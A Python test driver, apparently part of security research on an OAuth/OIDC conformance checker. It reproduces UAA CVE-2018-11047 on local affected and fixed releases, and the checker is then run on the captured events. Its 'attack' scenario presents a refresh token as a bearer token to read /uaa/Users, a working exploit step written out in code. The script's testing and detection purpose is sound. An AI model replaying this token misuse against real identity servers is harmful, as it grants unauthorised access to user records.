#!/usr/bin/env python3
"""UAA CVE-2018-11047 capture with the token response in the capture.
usage: driver.py <jar> <reference-model.json> <outdir> <secrets-dir>
One Logger proxy (one pipeline, one capture) per run. Through the proxy: the password grant at the token
endpoint (RFC 6749, Section 4.3), then GET /uaa/Users with the access token (conforming) or with the refresh
token (attack). The Checker of the same jar is then run on the events of the run."""
import base64, http.client, json, os, socket, subprocess, sys, time, urllib.parse, urllib.request

JAR, REF, OUT, SEC = sys.argv[1:5]
RELEASES = [("4.10.1", 13810), ("4.10.2", 13811)]     # affected, fixed
PROXY0 = 13820
CLIENT = "appclient"
SECRET = open(os.path.join(SEC, "client.secret")).read().strip()
PASSWORD = open(os.path.join(SEC, "user.password")).read().strip()

def via_proxy(pport, method, url, headers, body=None):
    c = http.client.HTTPConnection("127.0.0.1", pport, timeout=60)
    c.request(method, url, body=body, headers=headers)
    r = c.getresponse(); data = r.read(); c.close()
    return r.status, data

def wait_port(port, up=True, t=20):
    end = time.time() + t
    while time.time() < end:
        try:
            socket.create_connection(("127.0.0.1", port), 0.3).close()
            if up: return True
        except OSError:
            if not up: return True
        time.sleep(0.1)
    return False

pport = PROXY0
for release, port in RELEASES:
    base = "http://localhost:%d/uaa" % port
    rdir = os.path.join(OUT, release); os.makedirs(rdir, exist_ok=True)
    model = json.load(open(REF))
    model["presentation"]["acceptedKinds"] = ["access"]
    for c in model["constraints"]:
        if c["id"] == "R1": c["values"] = ["scim"]
        if c["id"] == "R2": c["values"] = [base + "/oauth/token"]
    json.dump(model, open(os.path.join(rdir, "model.json"), "w"), indent=1)
    jwks = urllib.request.urlopen(base + "/token_keys").read()
    summary = []
    for scenario in ("conforming", "attack"):
        for n in range(1, 6):
            d = os.path.join(rdir, scenario, str(n)); os.makedirs(d, exist_ok=True)
            for f in ("events.jsonl", "checker-report.json"):
                if os.path.exists(os.path.join(d, f)): os.remove(os.path.join(d, f))
            open(os.path.join(d, "jwks.json"), "wb").write(jwks)
            cfg = {"listeners": {str(pport): "User-Agent"},
                   "endpoints": [{"actor": "Client", "host": "localhost:%d" % port, "path": "*"}],
                   "eventLog": "events.jsonl", "protocol": "OIDC", "sessionId": "uaa", "webapp": "",
                   "defaultSource": "User-Agent", "labels": [],
                   "metadata": ["error", "grant_type", "token_type", "access_token", "refresh_token"],
                   "presentedTokens": {"bearer": True, "actors": ["Client"], "jwks": ["jwks.json"]}}
            json.dump(cfg, open(os.path.join(d, "config.json"), "w"), indent=1)
            log = open(os.path.join(d, "proxy.log"), "w")
            proxy = subprocess.Popen(["java", "-cp", JAR, "eu.fbk.msclogger.StandaloneProxy", "config.json"], cwd=d, stdout=log, stderr=subprocess.STDOUT)
            try:
                assert wait_port(pport), "proxy did not start"
                basic = base64.b64encode((CLIENT + ":" + SECRET).encode()).decode()
                form = urllib.parse.urlencode({"grant_type": "password", "username": "marissa", "password": PASSWORD})
                st, data = via_proxy(pport, "POST", base + "/oauth/token",
                                     {"Authorization": "Basic " + basic, "Content-Type": "application/x-www-form-urlencoded", "Accept": "application/json"}, form)
                assert st == 200, "token endpoint %d" % st
                tok = json.loads(data)
                presented = tok["access_token"] if scenario == "conforming" else tok["refresh_token"]
                st, data = via_proxy(pport, "GET", base + "/Users", {"Authorization": "Bearer " + presented, "Accept": "application/json"})
                users = st == 200 and b'"resources"' in data
                time.sleep(0.5)
            finally:
                proxy.terminate(); proxy.wait(); log.close()
                wait_port(pport, up=False)
            subprocess.run(["java", "-cp", JAR, "eu.fbk.msclogger.conformance.Checker", "../../model.json", "events.jsonl", "--json", "checker-report.json"],
                           cwd=d, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            rec = {"release": release, "scenario": scenario, "n": n, "presented": "access_token" if scenario == "conforming" else "refresh_token",
                   "http_status": st, "users_returned": users}
            json.dump(rec, open(os.path.join(d, "driver.log"), "w"))
            summary.append(rec); print(rec, flush=True)
            pport += 1
    open(os.path.join(rdir, "driver-summary.txt"), "w").write("".join(json.dumps(r) + "\n" for r in summary))
